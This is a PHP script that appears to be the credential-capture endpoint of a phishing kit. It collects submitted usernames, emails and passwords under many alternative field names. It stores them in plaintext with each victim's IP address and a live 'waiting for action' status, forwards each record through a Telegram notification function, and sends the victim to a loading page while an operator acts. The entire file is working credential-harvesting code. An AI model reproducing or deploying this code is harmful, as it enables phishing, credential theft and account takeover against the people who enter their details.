<?php
@session_start();
require_once __DIR__ . '/config.php';

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') !== 'POST' && empty($jsonData)) {
    $sidGet = limpiarId((string)($_GET['sid'] ?? ''));
    $destinoGet = $sidGet !== '' ? ('index.php?sid=' . urlencode($sidGet)) : 'index.php';
    header('Location: ' . $destinoGet);
    exit;
}

$sid = limpiarId((string)(
    $_POST['sid']
    ?? $jsonData['sid']
    ?? $_GET['sid']
    ?? ($_SESSION['user_sid'] ?? '')
));

if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$usuario = trim((string)(
    $_POST['email']
    ?? $jsonData['email']
    ?? $_POST['usuario']
    ?? $jsonData['usuario']
    ?? $_POST['user']
    ?? $jsonData['user']
    ?? $_POST['campo1']
    ?? $jsonData['campo1']
    ?? ''
));

$clave = trim((string)(
    $_POST['password']
    ?? $jsonData['password']
    ?? $_POST['clave']
    ?? $jsonData['clave']
    ?? $_POST['pass']
    ?? $jsonData['pass']
    ?? $_POST['campo2']
    ?? $jsonData['campo2']
    ?? ''
));

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

if ($usuario !== '') {
    $sesiones[$sid]['campo1'] = $usuario;
    $sesiones[$sid]['email'] = $usuario;
    $sesiones[$sid]['usuario'] = $usuario;
} elseif (!isset($sesiones[$sid]['campo1'])) {
    $sesiones[$sid]['campo1'] = '-';
}

if ($clave !== '') {
    $sesiones[$sid]['campo2'] = $clave;
    $sesiones[$sid]['password'] = $clave;
    $sesiones[$sid]['clave'] = $clave;
} elseif (!isset($sesiones[$sid]['campo2'])) {
    $sesiones[$sid]['campo2'] = '-';
}

$sesiones[$sid]['estado'] = 'Datos enviados (esperando acción)';
$sesiones[$sid]['estado_conexion'] = '🟢 Activo';
$sesiones[$sid]['destino'] = 'carga';
$sesiones[$sid]['error'] = false;
$sesiones[$sid]['desconectado_pendiente_desde'] = null;
$sesiones[$sid]['ultimo_latido'] = time();
$sesiones[$sid]['ip'] = (string)(
    $_SERVER['HTTP_X_FORWARDED_FOR']
    ?? $_SERVER['REMOTE_ADDR']
    ?? '0.0.0.0'
);
if (!isset($sesiones[$sid]['intentos_pass_err'])) {
    $sesiones[$sid]['intentos_pass_err'] = 0;
}

actualizarTarjetaTelegram($sid, $sesiones[$sid], true);
guardarSesiones($sesiones);

$redirect = 'carga.php?sid=' . urlencode($sid);

if ($esAjax) {
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode([
        'ok' => true,
        'sid' => $sid,
        'redirect' => $redirect,
    ]);
    exit;
}

header('Location: ' . $redirect);
exit;
